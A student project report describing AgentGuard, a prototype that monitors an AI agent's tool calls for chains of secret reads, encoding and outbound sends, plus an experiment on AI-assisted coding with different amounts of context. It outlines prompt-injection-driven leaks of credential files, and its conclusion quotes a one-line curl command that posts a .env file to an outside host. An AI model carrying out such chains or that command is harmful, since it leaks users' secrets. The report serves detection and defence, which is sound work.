# AgentGuard: Detecting Data Exfiltration Chains in AI-Agent Actions

**Practical Assignment 1 — Context Engineering & AI-Assisted Development**  
Course: AI-Assisted Software Development

Master's thesis: *Methods for Detecting and Countering Cyber Threats Posed by Autonomous AI Agents
in Secure Information Infrastructures*

Student: Bagila Zhussupova  
Date: 19.12.2026

Repository: https://github.com/vancouverunona/agentguard  
Prototype commit: `0a08131` · Final commit: `2278f0d`

> The report was drafted with AI assistance (Claude Code) and reviewed by the author;
> see section 3.3.

---

## 1. Project Description

### 1.1 Context and link to the thesis

This project is the first step of the master's thesis *"Methods for Detecting and Countering
Cyber Threats Posed by Autonomous AI Agents in Secure Information Infrastructures"*. It addresses
one sub-problem of the thesis: detecting and blocking multi-step data-exfiltration chains in the
tool calls of an autonomous AI agent **before** the actions are executed. The prototype will be
extended in the following practical assignments with further protection layers (least-privilege
policies for tools, taint tracking against indirect prompt injection).

### 1.2 Research problem

An autonomous AI agent performs tasks by calling tools — reading files, running shell commands,
sending HTTP requests or e-mails — without a human confirming each step. If the agent is
manipulated, for example by a prompt injection hidden in a web page it reads, or is simply
misconfigured, it can leak confidential data. Such a leak is rarely one suspicious action; it is
a chain of actions that each look harmless: (1) read a secret (`.env`, an SSH key, cloud
credentials), (2) optionally encode it (`base64`, `gzip`), (3) send it outside the protected
infrastructure. Checking actions in isolation either misses the chain or raises an alert for
every network request. The guard must therefore remember the recent actions of each session and
decide on every new action before it runs.

### 1.3 Development objective

Build a research prototype that (1) generates reproducible traces of agent actions, (2) parses
and validates them, (3) classifies each action as `sensitive_read`, `encode`, `exfil` or `other`
using a configurable policy, (4) decides `ALLOW`, `ALERT` or `BLOCK` for each action with a
per-session sliding window, and (5) writes every decision to an audit log and reports detection
metrics.

## 2. Requirements & Acceptance Criteria

The full specification is in `docs/requirements.md`; this section summarises it.

### 2.1 Input, output and policy

Input is a JSONL trace, one action per line (`session_id`, `step`, `ts`, `tool`, `args`,
`bytes_out`). The policy (`config/policy.json`) lists sensitive path patterns, encoding command
patterns, network tools, allowlisted domains and the window size W = 5. Output is one decision per
action (verdict, reason, category), an append-only audit log and a JSON report.

| Category | When |
|----------|------|
| sensitive_read | `read_file` of a sensitive path, or a shell command containing one |
| encode | shell command with an encoding pattern and no sensitive path |
| exfil | network tool whose destination domain is not allowlisted |
| other | everything else (including network calls to allowlisted domains) |

| Verdict / reason | When |
|------------------|------|
| ALLOW / NO_EXFIL | the action is not exfil |
| ALERT / EXFIL_WITHOUT_READ | exfil without a sensitive read in the last W steps |
| BLOCK / CHAIN_READ_EXFIL | exfil at most W steps after a sensitive read of the same session |
| BLOCK / CHAIN_READ_ENCODE_EXFIL | as above, with an encode after that read |

### 2.2 Components

| # | Component | Responsibility |
|---|-----------|----------------|
| C1 | simulator | seeded benign and malicious sessions with labels (test environment, not evaluated) |
| C2 | parser | JSONL → events; invalid lines reported with line numbers, never fatal |
| C3 | classifier | one event → category + reason (pure function) |
| C4 | audit log | append-only JSONL, one entry per action |
| C5 | reporter / CLI | counts per verdict/reason/session; precision, recall, F1 |
| C6 | ChainWindow | per-session sliding window; `check` (no state change), `mark`, `save`/`load` |

C1–C5 form the Week 1 prototype; C6 is the experimental functionality. For each session it
keeps only the step of the last sensitive read, the step of the last encode and the last marked
step. Its interface is `check(session_id, step, category) → Decision` (verdict before the action
runs), `mark(...)` (record an executed action), `save(path)` and `load(path, size)`. It is
specified by rules R1–R10 (R1–R5 are applied by `check` in this order):

| Rule | Requirement |
|------|-------------|
| R1 | Invalid input → `ValueError`: `session_id` a non-empty string of at most 128 characters; `step` an int ≥ 0; `category` a `Category` |
| R2 | `step` ≤ last marked step of the session → `ValueError` (steps must grow) |
| R3 | Category is not `exfil` → ALLOW / NO_EXFIL |
| R4 | `exfil` and last sensitive read `r` with `step − r ≤ W` → BLOCK; CHAIN_READ_ENCODE_EXFIL if an encode was marked after `r`, otherwise CHAIN_READ_EXFIL |
| R5 | `exfil` without such a read (none, or `step − r > W`) → ALERT / EXFIL_WITHOUT_READ |
| R6 | Sessions are independent |
| R7 | `check` never changes state |
| R8 | `mark` with `step` ≤ last marked step → `ValueError`, state unchanged |
| R9 | `save` → `load` gives a window with the same decisions (atomic write, SHA-256 checksum); a damaged or truncated file → `StateCorruptedError` |
| R10 | Window size must be an int ≥ 1, otherwise `ValueError` |

Integration requirement: on ALLOW or ALERT the action is executed and marked; on BLOCK it is not
executed and not marked; an action rejected with `ValueError` is logged as BLOCK / INVALID_ACTION.
Non-functional constraints: Python 3.11+, standard library only, deterministic output for a given
seed, every decision written to the audit log.

### 2.3 Acceptance criteria

| ID | Criterion (short form) | Comp. |
|----|------------------------|-------|
| AC-01 | A malformed trace line is reported with its line number; valid lines are still parsed | C2 |
| AC-02 | Reading a sensitive path → `sensitive_read / SENSITIVE_PATH`; other paths → `other` | C3 |
| AC-03 | Non-allowlisted destination → `exfil`; allowlisted domain or subdomain (any case) → `other` | C3 |
| AC-04 | Exactly one audit-log entry with all fields per parsed action | C4 |
| AC-05 | Same seed and parameters → byte-identical trace (equal SHA-256) | C1 |
| AC-06 | Exfil ≤ W steps after a read → BLOCK with the correct chain reason | C6 |
| AC-07 | Exfil without a read, or > W steps after it → ALERT / EXFIL_WITHOUT_READ | C6 |
| AC-08 | `check` never changes state | C6 |
| AC-09 | `save` → `load` keeps decisions; a damaged file raises `StateCorruptedError` | C6 |
| AC-10 | Sessions are independent | C6 |

### 2.4 Test cases

Twelve test cases were written before any implementation, with expected results derived from the
rules. **Development tests** (may be shared with the AI assistant):

| ID | Category | Input (W = 5, session s1) | Expected |
|----|----------|---------------------------|----------|
| DT-1 | typical | mark 0 READ, mark 1 OTHER; check 3 EXFIL | BLOCK / CHAIN_READ_EXFIL |
| DT-2 | typical | mark 0, 1 OTHER; check 2 EXFIL; check 2 OTHER | ALERT / EXFIL_WITHOUT_READ; ALLOW / NO_EXFIL |
| DT-3 | boundary | mark 10 READ; check 15 EXFIL (= W) | BLOCK / CHAIN_READ_EXFIL |
| DT-4 | boundary | mark 10 READ; check 16 EXFIL (= W + 1) | ALERT / EXFIL_WITHOUT_READ |
| DT-5 | invalid | check("", 0, EXFIL); check("s1", −1, EXFIL) | ValueError |
| DT-6 | invalid | mark 5 OTHER twice; check 6 EXFIL | ValueError; then ALERT (state unchanged) |

**Evaluation tests** ET-1…ET-6 (2 typical, 2 boundary, 2 invalid) were written by the author
alone and never shown to the AI assistant. They cover situations not used in the development
tests (W = 5):

| ID | Scenario | Expected |
|----|----------|----------|
| ET-1 | Secret read, encode and external send within the window | BLOCK / CHAIN_READ_ENCODE_EXFIL |
| ET-2 | Secret read in one session; send checked in two different sessions | BLOCK / CHAIN_READ_EXFIL in the original session; ALERT / EXFIL_WITHOUT_READ in the other |
| ET-3 | Encode performed before the secret read | BLOCK / CHAIN_READ_EXFIL |
| ET-4 | Read passed to `check` but not recorded with `mark` | ALLOW / NO_EXFIL for the read; ALERT / EXFIL_WITHOUT_READ for the send |
| ET-5 | Save, load, and load of a damaged state file | identical decision before and after loading; `StateCorruptedError` for the damaged file |
| ET-6 | Invalid window size, repeated step in `check`, session name over the length limit | `ValueError` for each invalid call |

The prototype itself is additionally covered by
unit and end-to-end tests for AC-01…AC-05.

## 3. Project Context & Prototype

### 3.1 Prepared context

The project context consists of: the requirements (problem, objective, data formats, categories,
verdicts, rules R1–R10, constraints), the project structure and README, the data models
(`models.py`: `Category`, `Verdict`, `Event`, `Decision`), the interfaces of all components, the
policy and a sample trace, and the development tests. `docs/context.md` lists which elements were
given to the assistant in each configuration.

### 3.2 Implemented initial functionality (Week 1)

The prototype (commit `0a08131`) implements C1–C5 in Python 3.11+ using only the standard
library. In Week 1 the decision step had no memory: every `exfil` action received
`ALERT / EXFIL_DETECTED`. All 41 prototype tests passed; the DT tests were skipped because
ChainWindow was intentionally not implemented. A demo run (seed 42, 100 sessions, 30 attack
sessions, 858 actions) produced 38 alerts: all 30 attacks were flagged (recall 1.0) together with
8 benign sessions that sent data to an unknown domain without reading a secret (precision 0.79).

### 3.3 Use of AI assistance

Claude Code (model Claude Opus 5.5) was used throughout and every significant interaction is
recorded in `devlog/devlog.csv`. Requirements sections 1–6 were drafted with the assistant and
approved by the author; the assistant proposed 14 candidate acceptance criteria, of which the
author selected 10; the development tests were drafted with the assistant and reviewed by the
author. The evaluation tests (cases and code) were written by the author alone; the assistant
never had access to them (`.claude/settings.json` denies access, and evaluation outputs were never
pasted into a session). The prototype code was generated with the assistant and verified with
tests.

## 4. Experimental Setup

**Research question.** How does adding project source code and development tests to the same
task specification affect the correctness of the AI-generated ChainWindow and the time needed to
make it work?

**Hypotheses** (fixed before the experiment, `docs/experiment_protocol.md`).
H1: the Exp. B solution passes at least as many evaluation tests as Exp. A and has fewer defects,
mainly integration defects with the project's types. H2: B needs less correction time but more
preparation time. H0: no difference in TPR or ND, because the task text already states the rules
precisely.

| Variable | Definition |
|----------|------------|
| Independent | Context given to the assistant: A = task text only; B = task text + 9 project files (README, models, classifier, audit log, pipeline, CLI, policy, sample trace, development tests) |
| Dependent | TPR on ET-1…ET-6, number of distinct defects (ND), TDT = T_impl + T_verif + T_corr (min) |
| Controlled | Starting commit `0a08131`; tool and model (Claude Code, Claude Opus 5.5) and settings; identical task text (SHA-256 `4a9339af…`); evaluation tests; machine |

**Conditions.** Both prompts were generated by `experiments/build_prompts.py`; B begins with the
byte-identical task text of A, followed by the project files taken from the starting commit. The
README in B was stripped of lines mentioning the hidden evaluation tests, so that neither session
knew such tests existed. Each session was started fresh in its own empty folder outside the
project (no history, no project memory, no automatic file access). Clarifying questions were not
allowed and only the first response was used. One deviation: the A prompt was first sent in a
session that had not been opened in the prepared empty folder; that run was discarded without
evaluation and A was repeated in the isolated folder. Prompts, raw responses and original solutions were
committed (`92b7bf8`) before evaluation.

## 5. Results & Discussion

### 5.1 Results

| Metric | Exp. A | Exp. B |
|--------|-------:|-------:|
| Total evaluation tests | 6 | 6 |
| Number of passed tests | 6 | 6 |
| Number of failed tests | 0 | 0 |
| Test Pass Rate, % | 100.0 | 100.0 |
| Number of identified defects | 0 | 0 |
| Implementation time, min | 1 | 1 |
| Verification time, min | 3 | 4 |
| Correction time, min | 0 | 0 |
| Total Development Time, min | 4 | 5 |

![A vs B](../experiments/chart_ab.png)

*Figure 1. Test pass rate, identified defects and development time for Exp. A and Exp. B.*

Both original solutions also passed all 47 project tests (prototype tests and DT-1…DT-6).
After integration of the selected solution, the evaluation tests were re-run on the final version
and again passed 6/6.

### 5.2 Discussion

**(1) How did context affect correctness?** On the selected evaluation cases, no difference was
detected: both solutions passed 6/6 and no defect was found. Hypothesis H0 is supported for this
task, model and test suite; H1 is not supported. With six tests, one test corresponds to 16.7
percentage points, so the experiment can only detect fairly large differences.

**(2) What defects appeared in each solution?** None was identified by the evaluation tests. A
qualitative difference is nevertheless visible: solution A stated that it had not seen
`models.py` and *assumed* that `Decision` accepts its fields as keyword arguments. The assumption
happened to be correct because `Decision` is a dataclass; with a different implementation of
`Decision` it would have been an integration defect. Solution B saw the project code and followed
its conventions (relative import, positional construction of `Decision` as in `pipeline.py`).

**(3) Which required less time?** Exp. A: TDT = 1 + 3 + 0 = 4 min; Exp. B: 1 + 4 + 0 = 5 min.
Generation took 44 s for A and 52 s for B, and the code was saved right away, so implementation is
about one minute in both cases. Correction time was zero, so the difference comes from
verification and is one minute, which is within the accuracy of manual timing. For this task
neither configuration was meaningfully faster. Preparing the extended context took additional
time before the experiment (selecting and assembling nine files, a prompt of 24 k instead of 4 k
characters); it is not part of TDT as defined in the assignment.

**(4) Which context elements influenced results?** The precise task text — exact reason strings,
rules R1–R10 in order, the interface and the list of types — was sufficient for a correct
implementation. Of the additional context, `models.py` visibly mattered (it removed A's assumption
about `Decision`); the pipeline code showed how `check` and `mark` are called. The experiment did
not isolate the contribution of individual elements: B received code and tests together, so
separating their effects would require further conditions (code only, tests only).

**(5) Limitations.** One task, one model, one run per condition, so the result is an observation
about this task, not a general law; generative output is not deterministic and a repeated run may
differ; A had to be repeated once because of a setup error (section 4). Six evaluation tests may
miss differences that exist. The task is small and almost
independent of the rest of the project, which favours the minimal context. The specification was
written very precisely, partly with the help of the same assistant, which may have made it
especially easy for the model to follow. Times are rounded to whole minutes and partly reconstructed from session timestamps.

### 5.3 Selected solution and integration

Both solutions are equal on all measured metrics. Solution B was selected because it follows the
project's conventions, does not rely on an assumption about `models.py` and validates loaded state
more strictly. It was integrated unchanged as `agentguard/chain_window.py`: for each action the
pipeline calls `check`; on ALLOW/ALERT the action is executed and marked, on BLOCK it is not
executed and not marked. All 53 project tests and the 6 evaluation tests pass (commit `2278f0d`).

After integration, the code was reviewed with the AI assistant in a second usage approach, Code
Review (devlog T08, `docs/code_review.md`). Each finding was reproduced with small probe traces.
Three minor defects in the CLI and audit log (an old log deleted before the input was validated,
unchecked label files, the log file reopened for every entry) were fixed with five new tests
(T09). The suite now has 58 tests, and the evaluation tests again pass 6/6. The decision logic and
ChainWindow were not changed.

![Detection](../experiments/chart_detection.png)

*Figure 2. Session-level detection on a simulated trace, before (Week 1) and after (Week 2)
integrating ChainWindow.*

On the simulated trace, ChainWindow turned the 8 false alarms of the Week 1 prototype into
`ALERT`s that no longer count as detected chains: precision rose from 0.79 to 1.00 with recall
unchanged at 1.00 (the same pattern for seeds 1–3 with 200 sessions). These scores are expected
by construction, because the simulator generates chains within the window and benign noise
without a preceding read; they show that the integration works, not how the detector performs on
real agent traffic.

## 6. Conclusion

The project delivered a working prototype of AgentGuard that detects data-exfiltration chains in
an agent's tool calls and blocks them before execution, with ten acceptance criteria and twelve
pre-defined test cases. In the controlled comparison, the AI assistant produced a correct
ChainWindow from the task specification alone as well as with extended project context: both
solutions passed 6/6 evaluation tests with no defects. In this experiment, therefore, additional
context did not improve correctness; its observable effect was that the solution with context did
not need to guess how the project's types are built. The most defensible conclusion is narrow:
for a small, precisely specified component, a complete specification was sufficient, and the
evaluation suite did not detect a difference between the two context configurations.

These conclusions are limited by the design of the experiment: one task, one model and one run
per condition (A had to be repeated once because of a setup error), six evaluation tests, manual
timing rounded to minutes, and a specification written with the help of the same assistant. The
detection results come from synthetic traces whose attacks fit the window by construction, so they
confirm the integration but not real-world performance. The code review also found two weaknesses
of the detector itself, which were deliberately left unchanged after the experiment. A whole chain
inside one shell command (`curl -d @/app/.env https://…`) is not detected, because shell commands
are never classified as exfiltration. In an offline trace with steps out of order, the sensitive
read is rejected as an invalid action, so the chain is missed. Spreading a chain over more than W
steps also turns BLOCK into ALERT, as rule R5 specifies.

Further work: repeat the experiment several times per condition and with a less detailed task text
to see whether context matters when the specification is incomplete; separate the effects of code
and tests; enlarge the evaluation suite; evaluate the detector on harder traces (chains longer
than the window, obfuscated commands) and on traces of a real agent framework; classify shell
commands with network clients as exfiltration and sort or reject out-of-order traces (findings F1
and F2 of the code review); add the next protection layers planned for the thesis.

## References

1. Taulli, T. *AI-Assisted Programming: Better Planning, Coding, Testing, and Deployment.*
   O'Reilly Media, 2024.
2. Mohan, G. *Full Stack Testing: A Practical Guide for Delivering High Quality Software.*
   O'Reilly Media, 2022.
3. Course lectures: "Generative Artificial Intelligence in Software Development";
   "Prompt Engineering and Context Management in Software Development".

## Appendices (in the repository)

- `docs/requirements.md` — full requirements, acceptance criteria, development tests
- `docs/experiment_protocol.md`, `docs/context.md` — protocol and context configurations
- `experiments/` — task text, prompts A and B, raw responses, original solutions, results
- `eval_tests/` — evaluation tests and their outputs
- `docs/code_review.md`, `experiments/code_review/probe.py` — code review and probe traces
- `devlog/devlog.csv` — development log
